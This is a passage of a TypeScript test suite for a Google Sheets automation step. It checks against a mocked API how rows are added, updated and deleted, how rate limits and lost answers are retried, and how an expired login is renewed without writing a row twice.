      expect(data.map(({ rowNumber }) => rowNumber)).toEqual([4, 9]);
      expect(google.taken()).toEqual([
        ...["read", "insert", "update"],
        ...["read", "update"],
        ...["read", "update"],
      ]);
      expect(shown().slice(1)).toEqual([
        "1 RJ01 50",
        "3 RJ01 20",
        "4 RJ01",
        " TOTAL - RJ01 70",
        "",
        "2 RJ02",
        " TOTAL - RJ02",
        "5 RJ03",
      ]);
    });

    test("it waits as long as Google asks", async () => {
      vi.useFakeTimers();
      try {
        let isBusy = true;
        google.intercept = ({ what }) =>
          what === "update" && isBusy
            ? refusal(403, "Slow down", "rateLimitExceeded")
            : undefined;
        const adding = add(visit("RJ01", "4"));
        await vi.advanceTimersByTimeAsync(29_000);
        expect(google.taken()).toEqual(["read", "insert", "update"]);
        isBusy = false;
        await vi.advanceTimersByTimeAsync(1_000);
        expect((await adding).data[0]?.rowNumber).toBe(4);
      } finally {
        vi.useRealTimers();
      }
    });

    test("it tries the same rows again when Google could not be reached", async () => {
      vi.useFakeTimers();
      try {
        // First the writing, and then the look whether the rows have moved.
        const lost = ["update", "read"];
        google.intercept = ({ what }) => {
          if (google.calls.length < 3 || what !== lost[0]) return undefined;
          lost.shift();
          throw new TemporaryError("Google could not be reached");
        };
        const adding = add(visit("RJ01", "4"));
        await vi.advanceTimersByTimeAsync(2_000 + 4_000);
        const { data, failed } = await adding;
        expect(failed).toEqual([]);
        expect(data[0]?.rowNumber).toBe(4);
        expect(google.taken()).toEqual([
          ...["read", "insert", "update"],
          "read",
          ...["read", "update"],
        ]);
        expect(shown().filter((row) => row === "")).toHaveLength(1);
      } finally {
        vi.useRealTimers();
      }
    });

    test("after some tries it fails, and says which rows are empty", async () => {
      refuse(Number.POSITIVE_INFINITY);
      const { failed } = await add(visit("RJ01", "4"));
      // Not a failure that is tried again, or the row would go in twice.
      expect(failed[0]?.error).toBeInstanceOf(PermanentError);
      expect(failed[0]?.error.message).toContain(
        "already put in row 4, and it is still empty. Delete it",
      );
      const asked = google.taken();
      expect(asked.filter((what) => what === "insert")).toHaveLength(1);
      expect(asked.filter((what) => what === "update")).toHaveLength(5);
    });

    test("it writes over no row that moved there while it waited", async () => {
      const { rows } = google.tab(SHEET);
      const before = structuredClone(rows);
      const moves: Record<string, () => unknown> = {
        "a new row at the top": () => rows.splice(1, 0, ["9", "RJ09", "5"]),
        "a new row just above": () => rows.splice(3, 0, ["9", "RJ09", "5"]),
        "a row that was deleted": () => rows.splice(1, 1),
        "somebody filled it": () => rows.splice(3, 1, ["9", "RJ09", "5"]),
        "a new column": () => {
          for (const row of rows) row.unshift("");
          rows[0]?.splice(0, 1, "Date");
        },
      };
      for (const [move, happen] of Object.entries(moves)) {
        rows.splice(0, rows.length, ...structuredClone(before));
        refuse(1, happen);
        const { failed } = await add(visit("RJ01", "4"));
        expect(failed[0]?.error, move).toBeInstanceOf(PermanentError);
        expect(failed[0]?.error.message, move).toContain("Rows moved while");
        expect(google.taken(), move).not.toContain("append");
        expect(shown().join(), move).not.toContain("4 RJ01");
      }
    });
  });

  describe("when the login ends before the rows are filled", () => {
    /** Ends the login as soon as this is asked for, once the rows are there. */
    const endAt = (...asked: string[]) => {
      google.intercept = ({ what }) => {
        const isHalfway = google.calls.some(({ what }) => what === "insert");
        if (!isHalfway || what !== asked[0]) return undefined;
        asked.shift();
        google.token = `token after ${asked.length} more`;
        return undefined;
      };
    };
    const newToken = () => google.token ?? "";
    const renewing = (
      renewLogin: (tries: number) => string | Promise<string>,
    ) => {
      let tries = 0;
      return {
        tries: () => tries,
        add: (...settings: object[]) =>
          runWith(
            {
              halfway: {
                ...halfway(google),
                renewLogin: async () => {
                  tries += 1;
                  const access_token = await renewLogin(tries);
                  return { id: "1", app: "google", secrets: { access_token } };
                },
              },
            },
            "google-sheets",
            google,
            ...settings.map((one) => ({ action: "add", ...one })),
          ),
      };
    };

    test("the step renews it and fills the same rows", async () => {
      const { add, tries } = renewing(newToken);
      endAt("update");
      const { data, failed } = await add(
        visit("RJ01", "4"),
        visit("RJ03", "5"),
      );
      expect(failed).toEqual([]);
      expect(data.map(({ rowNumber }) => rowNumber)).toEqual([4, 9]);
      expect(tries()).toBe(1);
      expect(google.taken()).toEqual([
        ...["read", "insert", "update"],
        ...["read", "update"],
      ]);
      expect(shown().slice(1)).toEqual([
        "1 RJ01 50",
        "3 RJ01 20",
        "4 RJ01",
        " TOTAL - RJ01 70",
        "",
        "2 RJ02",
        " TOTAL - RJ02",
        "5 RJ03",
      ]);
    });

    test("a numbered row in the empty end of a Google table is filled too", async () => {
      const { add, tries } = renewing(newToken);
      endAt("update");
      const { rows } = google.tab(SHEET);
      const next = rows.length + 1;
      google.tab(SHEET).tableRows = 700;
      const { data, failed } = await add({
        values: { Vehicle: "RJ04" },
        serialNumbers: [{ column: "Job" }],
      });
      expect(failed).toEqual([]);
      expect(data).toMatchObject([
        { rowNumber: next, row: { Job: "4", Vehicle: "RJ04" } },
      ]);
      expect(tries()).toBe(1);
      expect(google.taken()).toEqual([
        ...["table", "read", "insert", "update"],
        ...["read", "update"],
      ]);
    });

    test("two tabs of one step are both filled", async () => {
      const [first, second] = [0, 77].map((sheetId) => ({
        sheetId,
        title: `Tab ${sheetId}`,
        rows: structuredClone(google.tab(SHEET).rows),
      }));
      google.put(SHEET, first ?? {}, second ?? {});
      const { add } = renewing(newToken);
      let inserted = 0;
      google.afterwards = ({ what }) => {
        if (what === "insert") inserted += 1;
        if (inserted === 2) google.token = "new token";
      };
      const { data, failed } = await add(
        visit("RJ01", "4"),
        visit("RJ01", "5", { sheetId: 77 }),
      );
      expect(failed).toEqual([]);
      expect(data.map(({ rowNumber }) => rowNumber)).toEqual([4, 4]);
      expect(inserted).toBe(2);
      for (const [sheetId, job] of [
        [0, "4"],
        [77, "5"],
      ] as const) {
        const { rows } = google.tab(SHEET, sheetId);
        expect(rows).toHaveLength(8);
        expect(rows[3]?.slice(0, 2)).toEqual([job, "RJ01"]);
      }
    });

    test("it can also end while the step waits and looks again", async () => {
      const { add, tries } = renewing(newToken);
      endAt("read");
      const { intercept } = google;
      let isBusy = true;
      google.intercept = (call) => {
        if (call.what !== "update" || !isBusy) return intercept(call);
        isBusy = false;
        throw new BusyError("60 writes a minute", 1);
      };
      const { data, failed } = await add(visit("RJ01", "4"));
      expect(failed).toEqual([]);
      expect(data[0]?.rowNumber).toBe(4);
      expect(tries()).toBe(1);
      expect(google.taken()).toEqual([
        ...["read", "insert", "update"],
        "read",
        ...["read", "update"],
      ]);
    });

    test("the look after the writing uses the new login too", async () => {
      const { add } = renewing(newToken);
      endAt("update");
      // The formula changes in the row above, so the step looks where it is now.
      google.afterwards = ({ what }) => {
        const row = google.tab(SHEET).rows[2];
        if (what === "read" && google.calls.length > 1 && row) row[2] = "21";
      };
      const { data, failed } = await add(visit("RJ01", "4"));
      expect(failed).toEqual([]);
      expect(data[0]?.rowNumber).toBe(4);
    });

    test("a row that somebody moved meanwhile is not written over", async () => {
      const { add } = renewing(() => {
        google.tab(SHEET).rows.splice(1, 0, ["9", "RJ09", "5"]);
        return newToken();
      });
      endAt("update");
      const { failed } = await add(visit("RJ01", "4"));
      expect(failed[0]?.error).toBeInstanceOf(PermanentError);
      expect(failed[0]?.error.message).toContain("Rows moved while");
      expect(shown().join()).not.toContain("4 RJ01");
    });

    test("it tries the renewal again when that could not be reached", async () => {
      vi.useFakeTimers();
      try {
        const { add, tries } = renewing((n) => {
          if (n === 1) throw new TemporaryError("Google answered 503");
          return newToken();
        });
        endAt("update");
        const adding = add(visit("RJ01", "4"));
        await vi.advanceTimersByTimeAsync(2_000);
        expect((await adding).data[0]?.rowNumber).toBe(4);
        expect(tries()).toBe(2);
        expect(google.taken()).toEqual([
          ...["read", "insert", "update"],
          ...["read", "update"],
        ]);
      } finally {
        vi.useRealTimers();
      }
    });

    test("it fails for good and names the empty row when Google refuses", async () => {
      const refusals: [string, () => string][] = [
        [
          "Connect it again in Credentials. This step has",
          () => {
            throw new SignInExpiredError(
              "Google no longer accepts this login. Connect it again in Credentials.",
            );
          },
        ],
        // It gives a new one, and does not take it either.
        ["did not accept the login. This step has", () => "another"],
      ];
      for (const [reason, renew] of refusals) {
        google.token = null;
        const { add, tries } = renewing(renew);
        endAt("update");
        const { failed } = await add(visit("RJ01", "4"));
        // Not a login that the engine renews, or the row would go in twice.
        expect(failed[0]?.error).toBeInstanceOf(PermanentError);
        expect(failed[0]?.error.message).toContain(reason);
        expect(failed[0]?.error.message).toContain(
          "already put in row 4, and it is still empty. Delete it",
        );
        expect(tries()).toBe(1);
        const asked = google.taken();
        expect(asked.filter((what) => what === "insert")).toHaveLength(1);
        expect(shown().join()).not.toContain("4 RJ01");
        google.tab(SHEET).rows.splice(3, 1);
      }
    });

    test("one that ended before the first request is left to the engine", async () => {
      const { add, tries } = renewing(newToken);
      google.token = "another";
      const { failed } = await add(visit("RJ01", "4"));
      expect(failed[0]?.error).toBeInstanceOf(SignInExpiredError);
      expect(tries()).toBe(0);
      expect(google.taken()).toEqual(["read"]);
    });
  });

  test("a refusal is not tried again, and the message names the empty row", async () => {
    google.intercept = ({ what }) =>
      what === "update" ? refusal(403, "Protected", "forbidden") : undefined;
    const { failed } = await add(visit("RJ01", "4"));
    expect(failed[0]?.error).toBeInstanceOf(PermanentError);
    expect(failed[0]?.error.message).toContain("already put in row 4");
    expect(google.taken()).toEqual(["read", "insert", "update"]);
  });

  test("a lost answer leaves a doubt", async () => {
    for (const at of ["insert", "update"]) {
      google.intercept = ({ what }) =>
        what === at ? refusal(503, "Unavailable") : undefined;
      const { failed } = await add(visit("RJ01", "4"));
      expect(failed[0]?.error, at).toBeInstanceOf(NoAnswerError);
    }
  });
});

describe("updating rows", () => {
  const update = (...settings: object[]) => act(google, "update", ...settings);
  const asha = {
    updateConditions: [where("Name", "equals", "Asha")],
  };

  test("one read and one write are enough, and an empty value erases nothing", async () => {
    const { given, changed } = await update(
      { ...asha, values: { Status: "Called" } },
      {
        updateConditions: [where("Name", "equals", "Mina")],
        values: { Phone: "007", Status: "" },
      },
      {
        updateConditions: [where("Name", "equals", "Nobody")],
        values: { Status: "x" },
      },
    );
    expect(google.taken()).toEqual(["read", "update"]);
    expect(
      Object.fromEntries(given.map(({ from, data }) => [from[0], data])),
    ).toEqual({
      0: {
        rowNumber: 2,
        row: { Name: "Asha", Phone: "0987", Status: "Called" },
        result: "updated",
      },
      1: {
        rowNumber: 5,
        row: { Name: "Mina", Phone: "007", Status: "New" },
        result: "updated",
      },
      2: { rowNumber: null, row: {}, result: "not found" },
    });
    expect(changed).toEqual({ "0:2:2": "Called", "0:5:1": "007" });
  });

  test("items that change the same row all know what it holds in the end", async () => {
    const { given, changed } = await update(
      { ...asha, values: { Status: "Called" } },
      { ...asha, values: { Status: "Won", Phone: "007" } },
    );
    const row = { Name: "Asha", Phone: "007", Status: "Won" };
    expect(given.map(({ from, data }) => [from[0], data])).toEqual([
      [0, { rowNumber: 2, row, result: "updated" }],
      [1, { rowNumber: 2, row, result: "updated" }],
    ]);
    expect(google.tab(SHEET).rows[1]).toEqual(["Asha", "007", "Won"]);
    expect(changed).toEqual({ "0:2:1": "007", "0:2:2": "Won" });
  });

  test("rows that move while the step writes are reported, and stay somebody else's", async () => {
    const written = [...google.tab(SHEET).rows];
    const cases: Record<string, (rows: string[][]) => void> = {
      "a row above": (rows) => rows.splice(1, 0, ["Zoe", "5", "New"]),
      deleted: (rows) => rows.splice(1, 1),
      "deleted, and nothing below": (rows) => rows.splice(1),
      sorted: (rows) => rows.splice(1, 4, ...rows.slice(1).reverse()),
    };
    for (const [name, move] of Object.entries(cases)) {
      for (const isBusy of [false, true]) {
        const { rows } = google.tab(SHEET);
        rows.splice(0, rows.length, ...written.map((row) => [...row]));
        google.taken();
        google.intercept = ({ what }) => {
          if (what === "update") move(rows);
          // The second reading.
          const isSecond = google.calls.length > 1 && what === "read";
          if (isBusy && isSecond) throw new BusyError("60 reads", 1_000);
          return undefined;
        };
        const { failed, changed } = await update({
          ...asha,
          values: { Status: "Called" },
        });
        // Not a failure that is tried again, or nobody would hear of row 2.
        expect(failed[0]?.error, name).toBeInstanceOf(PermanentError);
        expect(failed[0]?.error.message).toContain("changed row 2");
        // A trigger still has to see the rest of that row.
        expect(changed).toEqual({ "0:2:2": "Called" });
      }
    }
  });

  test("a condition that a formula undoes is no sign of a row that moved", async () => {
    google.tab(SHEET, 77).rows = [
      ["Bill", "Paid", "Open"],
      ["7", "", "yes"],
      ["8", "", "yes"],
    ];
    google.intercept = ({ what }) => {
      const row = google.tab(SHEET, 77).rows[1];
      if (what === "update" && row) row[2] = "no";
      return undefined;
    };
    const { data, changed } = await update({
      sheetId: 77,
      updateConditions: [
        where("Bill", "equals", "7"),
        where("Open", "equals", "yes"),
      ],
      values: { Paid: "today" },
    });
    expect(data).toEqual([
      {
        rowNumber: 2,
        row: { Bill: "7", Paid: "today", Open: "no" },
        result: "updated",
      },
    ]);
    expect(changed).toEqual({ "77:2:1": "today", "77:2:2": "no" });
  });

  test("several rows that match stop it, unless the first one or all are asked for", async () => {
    const both = {
      updateConditions: [where("Status", "equals", "New")],
      values: { Phone: "1" },
    };
    const { failed } = await update(both);
    expect(failed[0]?.error.message).toContain("2 rows match, such as 2, 5");
    const { data } = await update({ ...both, ifSeveralToUpdate: "first" });
    expect(data[0]?.rowNumber).toBe(2);
    const { given } = await update({ ...both, ifSeveralToUpdate: "all" });
    expect(given.map(({ from, data }) => [from[0], data.rowNumber])).toEqual([
      [0, 2],
      [0, 5],
    ]);
    expect(google.tab(SHEET).rows.map((row) => row[1])).toEqual([
      ...["Phone", "1", "123", undefined, "1"],
    ]);
  });

  test("a formula in the same row counts as written by us", async () => {
    google.tab(SHEET, 77).rows = [
      ["Price", "Total"],
      ["10", "11.8"],
    ];
    google.afterwards = () => {};
    google.intercept = ({ what }) => {
      if (what === "update") google.tab(SHEET, 77).rows[1] = ["20", "23.6"];
      return undefined;
    };
    const { changed } = await update({
      sheetId: 77,
      updateConditions: [where("Total", "equals", "11.8")],
      values: { Price: "20" },
    });
    expect(changed).toEqual({ "77:2:0": "20", "77:2:1": "23.6" });
  });

  test("settings that would not be safe to send twice are refused", () => {
    const { input } = nodeOf("google-sheets");
    const problems = (settings: object) =>
      input
        .safeParse({
          action: "update",
          spreadsheetId: SHEET,
          sheetId: 0,
          ...settings,
        })
        .error?.issues.map(({ message }) => message);
    expect(
      problems({
        updateConditions: [where("status ", "equals", "New")],
        values: { Status: "Done" },
      }),
    ).toEqual([expect.stringContaining("cannot find the row by it")]);
    expect(
      problems({
        updateConditions: [],
        values: { Status: "Done" },
      }),
    ).toEqual(["Add a condition that says which row"]);
    expect(problems({ ...asha, values: {} })).toEqual([
      "Add at least one column",
    ]);
  });
});

test("steps that write to one spreadsheet take turns, also after one that fails", async () => {
  const settings = { updateConditions: [where("Name", "equals", "Mina")] };
  const [broken, , updated] = await Promise.all([
    act(google, "add", { values: { City: "Pune" } }),
    // Mina moves up by a row while the next one waits for its turn.
    act(google, "delete", {
      deleteConditions: [where("Name", "equals", "Asha")],
    }),
    act(google, "update", {
      ...settings,
      values: { Status: "Won" },
    }),
  ]);
  expect(broken.failed).toHaveLength(1);
  expect(updated.data).toMatchObject([
    { rowNumber: 4, row: { Name: "Mina", Status: "Won" } },
  ]);
});

describe("what Google says", () => {
  const values = { Name: "Tara" };
  const failing = async (at: string, answer: ReturnType<typeof refusal>) => {
    google.intercept = ({ what }) => (what === at ? answer : undefined);
    const { failed } = await act(google, "add", { values });
    return failed[0]?.error;
  };

  test("“too many requests” can also come as a 403", async () => {
    for (const reason of ["rateLimitExceeded", "userRateLimitExceeded"]) {
      const error = await failing("append", refusal(403, "Slow down", reason));
      expect(error).toBeInstanceOf(BusyError);
    }
    const error = await failing(
      "append",
      refusal(403, "The caller does not have permission", "forbidden"),
    );
    expect(error).toBeInstanceOf(PermanentError);
    expect(error).not.toBeInstanceOf(BusyError);
  });

  test("only a write leaves a doubt after an error of Google's own", async () => {
    const broken = refusal(503, "The service is currently unavailable.");
    expect(await failing("read", broken)).toBeInstanceOf(TemporaryError);
    expect(await failing("append", broken)).toBeInstanceOf(NoAnswerError);
    const slow = refusal(408, "Request timeout");
    expect(await failing("read", slow)).toBeInstanceOf(TemporaryError);
    expect(await failing("append", slow)).toBeInstanceOf(NoAnswerError);
  });

  test("a row that is there never counts as failed because of a long answer", async () => {
    google.afterwards = ({ what }) => {
      if (what !== "read" && what !== "table")
        throw new AnswerTooLargeError("more than 5 MB");
    };
    const wanted = [where("Name", "equals", "Asha")];
    for (const [action, settings] of [
      ["add", { values }],
      ["update", { updateConditions: wanted, values: { Status: "Called" } }],
    ] as const) {
      const { failed } = await act(google, action, settings);
      expect(failed[0]?.error, action).toBeInstanceOf(NoAnswerError);
    }
    // This one looks again by itself.
    const { given } = await act(google, "delete", {
      deleteConditions: wanted,
    });
    expect(given[0]?.branch).toBe("deleted");
    expect(google.tab(SHEET).rows).toHaveLength(5);
  });

  test("a read whose answer is lost is no doubt", async () => {
    google.intercept = () => {
      throw new NoAnswerError("lost");
    };
    const { failed } = await act(google, "add", { values });
    expect(failed[0]?.error).toBeInstanceOf(TemporaryError);
  });

  test("a spreadsheet that is not shared, and an API that is switched off", async () => {
    const other = SHEET.replace("1A", "2B");
    const { failed } = await act(google, "find", {
      spreadsheetId: other,
    });
    expect(failed[0]?.error.message).toContain("cannot find this spreadsheet");
    const off = refusal(403, "It is disabled", "accessNotConfigured");
    expect((await failing("read", off))?.message).toContain("not switched on");
  });

  test("the login goes along, and reads say that they only read", async () => {
    await act(google, "add", { values });
    const reads = {
      onlyReads: true,
      headers: { Authorization: "Bearer token" },
    };
    expect(google.calls).toMatchObject([
      { request: reads },
      { request: reads },
      { request: { onlyReads: false } },
    ]);
  });
});

test("a column that was gone when somebody last looked is reported by its place", () => {
  const seen = {
    spreadsheet: "Leads",
    tab: "2026",
    columns: ["Name", "Phone"],
    connectionId: "connection-1",
  };
  const problemsOf = (
    action: string,
    settings: object,
    looked: object = seen,
  ) =>
    checkSettings(
      nodeOf(action === "watch" ? "google-sheets-trigger" : "google-sheets"),
      {
        action,
        spreadsheetId: SHEET,
        sheetId: "0",
        seen: looked,
        ...settings,
      } as JsonObject,
    ).map(({ setting }) => setting);
  const mobile = [{ column: "Mobile", operator: "is_empty" }];
  const values = { " name": "Asha", Mobile: "1" };

  expect(problemsOf("add", { values })).toEqual(["values.Mobile"]);
  const inGroup = { values: { Name: "Asha" }, groupConditions: mobile };
  expect(problemsOf("add", { ...inGroup, position: "under-group" })).toEqual([
    "groupConditions.0.column",
  ]);
  expect(problemsOf("add", inGroup)).toEqual([]);
  expect(problemsOf("find", { findConditions: mobile })).toEqual([
    "findConditions.0.column",
  ]);
  expect(
    problemsOf("update", {
      updateConditions: mobile,
      values: { City: "" },
    }),
  ).toEqual(["updateConditions.0.column", "values.City"]);
  const columns = ["Phone", "Mobile"];
  expect(problemsOf("watch", { columns })).toEqual(["columns.1"]);
  // Those are not shown then, and do nothing.
  expect(problemsOf("watch", { on: "added", columns })).toEqual([]);
  // Another tab was chosen, and its columns could not be read.
  const unread = { ...seen, columns: null };
  expect(problemsOf("add", { values }, unread)).toEqual([
    "values. name",
    "values.Mobile",
  ]);
});

describe("deleting rows", () => {
  const remove = (...settings: object[]) => act(google, "delete", ...settings);
  const name = (compareTo: string, more: object = {}) => ({
    deleteConditions: [where("Name", "equals", compareTo)],
    ...more,
  });
  const names = () => google.tab(SHEET).rows.map(([name]) => name ?? "");

  test("rows of one step go in one request, and each says what was in it", async () => {
    const { given, changed } = await remove(
      name("Mina"),
      name("Asha"),
      name("Nobody"),
      { sheetId: 77, deleteConditions: [where("No.", "equals", "7")] },
    );
    expect(google.taken()).toEqual(["read", "delete", "read"]);
    expect(names()).toEqual(["Name", "Ravi", ""]);
    expect(google.tab(SHEET, 77).rows).toEqual([["No."]]);
    expect(
      Object.fromEntries(
        given.map(({ from, branch, data }) => [from[0], [branch, data]]),
      ),
    ).toEqual({
      0: [
        "deleted",
        {
          rowNumber: 5,
          row: { Name: "Mina", Phone: "", Status: "New" },
          result: "deleted",
        },
      ],
      1: [
        "deleted",
        {
          rowNumber: 2,
          row: { Name: "Asha", Phone: "0987", Status: "New" },
          result: "deleted",
        },
      ],
      2: ["not-found", { rowNumber: null, row: {}, result: "not found" }],
      3: ["deleted", { rowNumber: 2, row: { "No.": "7" }, result: "deleted" }],
    });
    expect(Object.keys(changed)).toHaveLength(3);
  });

  test("when several rows fit, none goes unless all may", async () => {
    const isNew = { deleteConditions: [where("Status", "equals", "New")] };
    const { failed } = await remove(isNew);
    expect(failed[0]?.error.message).toMatch(/^2 rows match, such as 2, 5, so/);
    expect(google.taken()).toEqual(["read"]);
    const { data } = await remove({ ...isNew, ifSeveralToDelete: "all" });
    expect(data.map(({ rowNumber }) => rowNumber)).toEqual([2, 5]);
    expect(names()).toEqual(["Name", "Ravi", ""]);
  });

  test("two items may want the same row gone", async () => {
    const { data } = await remove(name("Ravi"), name("ravi "), name("Ravi"));
    expect(
      data.filter(({ rowNumber }) => rowNumber === 3).length,
    ).toBeGreaterThan(1);
    expect(names()).toEqual(["Name", "Asha", "", "Mina"]);
  });

  test("a missing value deletes nothing", async () => {
    const { given } = await remove(name(""));
    expect(given[0]?.branch).toBe("not-found");
    expect(google.taken()).toEqual(["read"]);
  });

  test("the last row of a tab without empty ones can go", async () => {
    const bills = google.tab(SHEET, 77);
    bills.rowCount = 2;
    const { data } = await remove({
      sheetId: 77,
      deleteConditions: [where("No.", "equals", "7")],
    });
    expect(data).toHaveLength(1);
    expect(bills.rows).toEqual([["No."]]);
  });

  test("rows that move while the step deletes are reported", async () => {
    google.afterwards = ({ what }) => {
      if (what === "read") google.tab(SHEET).rows.splice(1, 0, ["Udo"]);
      google.afterwards = () => {};
    };
    const { failed, changed } = await remove(name("Ravi"));
    expect(failed[0]?.error).toBeInstanceOf(PermanentError);
    expect(failed[0]?.error.message).toContain("Rows seem to have moved");
    expect(changed).toEqual({});
  });

  test("the look after deleting waits for its turn", async () => {
    let reads = 0;
    google.intercept = ({ what }) => {
      if (what === "read" && ++reads === 2) {
        throw new BusyError("There is no room", 20);
      }
      return undefined;
    };
    const { data } = await remove(name("Ravi"));
    expect(data[0]?.rowNumber).toBe(3);
    expect(google.taken()).toEqual(["read", "delete", "read", "read"]);
  });

  test("a lost answer is looked up, and a row that is gone was deleted", async () => {
    google.afterwards = ({ what }) => {
      if (what === "delete") throw new NoAnswerError("No answer");
    };
    const { given, changed } = await remove(name("Ravi"));
    expect(given).toMatchObject([
      {
        branch: "deleted",
        data: {
          rowNumber: 3,
          row: { Name: "Ravi", Status: "Called" },
          result: "deleted",
        },
      },
    ]);
    expect(Object.keys(changed)).toHaveLength(1);
    expect(google.taken()).toEqual(["read", "delete", "read"]);
    expect(names()).toEqual(["Name", "Asha", "", "Mina"]);
  });

  test("a request that never arrived is sent again", async () => {
    google.intercept = ({ what }) => {
      if (what === "delete") throw new NoAnswerError("No answer");
      return undefined;
    };
    const { failed } = await remove(name("Ravi"));
    // The row is still there, so nobody has to be asked.
    expect(failed[0]?.error).toBeInstanceOf(TemporaryError);
    google.intercept = () => undefined;
    const { given } = await remove(name("Ravi"));
    expect(given[0]?.branch).toBe("deleted");
  });

  test("when nobody can look either, a second try deletes no other row", async () => {
    google.afterwards = ({ what }) => {
      if (what !== "delete") return;
      google.intercept = ({ what }) =>
        what === "read" ? refusal(403, "No access") : undefined;
      throw new NoAnswerError("No answer");
    };
    const { failed } = await remove(name("Ravi"));
    expect(failed[0]?.error).toBeInstanceOf(NoAnswerError);
    google.intercept = () => undefined;
    const { given } = await remove(name("Ravi"));
    expect(given[0]?.branch).toBe("not-found");
    expect(names()).toEqual(["Name", "Asha", "", "Mina"]);
  });
});

describe("names that stand in another row", () => {
  const headingRow = 3;
  const rows = () => google.tab(SHEET).rows;
  beforeEach(() => {
    google.tab(SHEET).rows = [["Our leads"], [], ...rows()];
  });
  const isAsha = [where("Name", "equals", "Asha")];

  test("every action finds the right row", async () => {
    const found = await act(google, "find", { headingRow });
    expect(found.data.map(({ rowNumber }) => rowNumber)).toEqual([4, 5, 7]);

    const updated = await act(google, "update", {
      headingRow,
      updateConditions: isAsha,
      values: { Status: "Won" },
    });
    expect(updated.data).toMatchObject([{ rowNumber: 4, result: "updated" }]);
    expect(rows()[3]).toEqual(["Asha", "0987", "Won"]);
    expect(updated.changed).toEqual({ "0:4:2": "Won" });

    const values = { Name: "Tara" };
    const added = await act(google, "add", { headingRow, values });
    expect(added.data).toMatchObject([{ rowNumber: 8 }]);
    const placed = await act(
      google,
      "add",
      { headingRow, values, position: "top" },
      {
        headingRow,
        values: { Name: "Udo" },
        position: "under-group",
        groupConditions: isAsha,
      },
    );
    expect(placed.data.map(({ rowNumber }) => rowNumber)).toEqual([4, 6]);
    expect(rows().map(([name]) => name)).toEqual([
      ...["Our leads", undefined, "Name", "Tara", "Asha", "Udo", "Ravi"],
      ...[undefined, "Mina", "Tara"],
    ]);

    const deleted = await act(google, "delete", {
      headingRow,
      deleteConditions: isAsha,
    });
    expect(deleted.data).toMatchObject([{ rowNumber: 5 }]);
    expect(rows()[4]?.[0]).toBe("Udo");
  });

  test("a table that ends with an empty row is filled from there", async () => {
    google.tab(SHEET).tableHeading = headingRow;
    google.tab(SHEET).tableRows = 12;
    const { data } = await act(google, "add", {
      headingRow,
      values: { Name: "Tara" },
    });
    expect(data).toMatchObject([{ rowNumber: 8 }]);
  });

  test("a row that the tab does not have is named", async () => {
    google.tab(SHEET).rowCount = 10;
    const { failed } = await act(google, "add", {
      headingRow: 50,
      values: { Name: "Tara" },
    });
    expect(failed[0]?.error.message).toContain("Row 50 of the tab");
  });
});
